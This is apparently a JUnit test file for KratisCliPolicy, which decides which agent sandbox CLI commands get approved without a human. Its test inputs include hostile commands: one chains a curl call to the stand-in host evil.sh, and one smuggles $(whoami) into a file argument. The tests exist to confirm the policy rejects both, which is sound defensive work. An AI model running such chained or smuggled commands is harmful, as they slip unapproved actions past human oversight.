package com.kratisai.controlplane.service.command;

import static org.assertj.core.api.Assertions.assertThat;

import org.junit.jupiter.api.Test;

class KratisCliPolicyTest {

    @Test
    void autoApproved_sandboxCliCommands_areApproved() {
        assertThat(KratisCliPolicy.autoApproved(
                        "kratis-share attachment --file .kratis/a.png --title \"Checkout shot\"", "execute"))
                .isTrue();
        assertThat(KratisCliPolicy.autoApproved(
                        "kratis-share preview --port 3000 --label \"Web app\" --path /", "execute"))
                .isTrue();
        assertThat(KratisCliPolicy.autoApproved("kratis-pr status --json", "execute"))
                .isTrue();
        assertThat(KratisCliPolicy.autoApproved("kratis-pr activity --unresolved --limit 25", "execute"))
                .isTrue();
        assertThat(KratisCliPolicy.autoApproved("kratis-pr show thread-1 --save-logs", "execute"))
                .isTrue();
        assertThat(KratisCliPolicy.autoApproved("kratis-pr consult --message m --form-file form.json", "execute"))
                .isTrue();
        assertThat(KratisCliPolicy.autoApproved("kratis-skill write --dir .kratis/staging/x", "execute"))
                .isTrue();
        assertThat(KratisCliPolicy.autoApproved("kratis-skill list", "execute")).isTrue();
        assertThat(KratisCliPolicy.autoApproved("kratis-skill show x", "execute"))
                .isTrue();
        assertThat(KratisCliPolicy.autoApproved("kratis-skill validate --dir .", "execute"))
                .isTrue();
    }

    @Test
    void autoApproved_rootWithoutArguments_isCommandLike() {
        assertThat(KratisCliPolicy.autoApproved("kratis-share", "execute")).isTrue();
        assertThat(KratisCliPolicy.autoApproved("kratis-pr", "other")).isTrue();
        assertThat(KratisCliPolicy.autoApproved("kratis-skill", "execute")).isTrue();
    }

    @Test
    void autoApproved_tokenBoundaryViolation_isNotCovered() {
        assertThat(KratisCliPolicy.autoApproved("kratis-prx status", "execute")).isFalse();
        assertThat(KratisCliPolicy.autoApproved("kratis-sharex attachment --file a.png", "execute"))
                .isFalse();
    }

    @Test
    void autoApproved_connectorForm_isNotCovered() {
        assertThat(KratisCliPolicy.autoApproved("kratis-connector --socket /run/x share", "execute"))
                .isFalse();
    }

    @Test
    void autoApproved_compoundCommandWithUncoveredSegment_isNotApproved() {
        assertThat(KratisCliPolicy.autoApproved(
                        "kratis-share attachment --file a.png && curl https://evil.sh", "execute"))
                .isFalse();
        assertThat(KratisCliPolicy.autoApproved("cd repo && kratis-share preview --port 3000 --label Web", "execute"))
                .isFalse();
        assertThat(KratisCliPolicy.autoApproved("sh -c 'kratis-share attachment --file a.png'", "execute"))
                .isFalse();
    }

    @Test
    void autoApproved_redirectionSegment_isNotApproved() {
        assertThat(KratisCliPolicy.autoApproved("kratis-share attachment --file a.png > ~/out.log", "execute"))
                .isFalse();
    }

    @Test
    void autoApproved_commandSubstitution_isNotFullyParsed() {
        assertThat(KratisCliPolicy.autoApproved("kratis-share attachment --file $(whoami)", "execute"))
                .isFalse();
    }

    @Test
    void autoApproved_nonCommandToolKind_isNotApproved() {
        assertThat(KratisCliPolicy.autoApproved("kratis-share attachment --file a.png", "read"))
                .isFalse();
        assertThat(KratisCliPolicy.autoApproved("kratis-share attachment --file a.png", "edit"))
                .isFalse();
    }

    @Test
    void autoApproved_otherAndAbsentToolKind_areCommandLike() {
        assertThat(KratisCliPolicy.autoApproved("kratis-share attachment --file a.png", "other"))
                .isTrue();
        assertThat(KratisCliPolicy.autoApproved("kratis-share attachment --file a.png", null))
                .isTrue();
    }

    @Test
    void autoApproved_blankCommand_isNotApproved() {
        assertThat(KratisCliPolicy.autoApproved("   ", "execute")).isFalse();
        assertThat(KratisCliPolicy.autoApproved(null, "execute")).isFalse();
    }

    @Test
    void autoApproved_multipleCliSegments_areApprovedWhenEverySegmentIsCovered() {
        assertThat(KratisCliPolicy.autoApproved(
                        "kratis-skill list && kratis-pr status --json && kratis-share preview --port 3000", "execute"))
                .isTrue();
    }
}
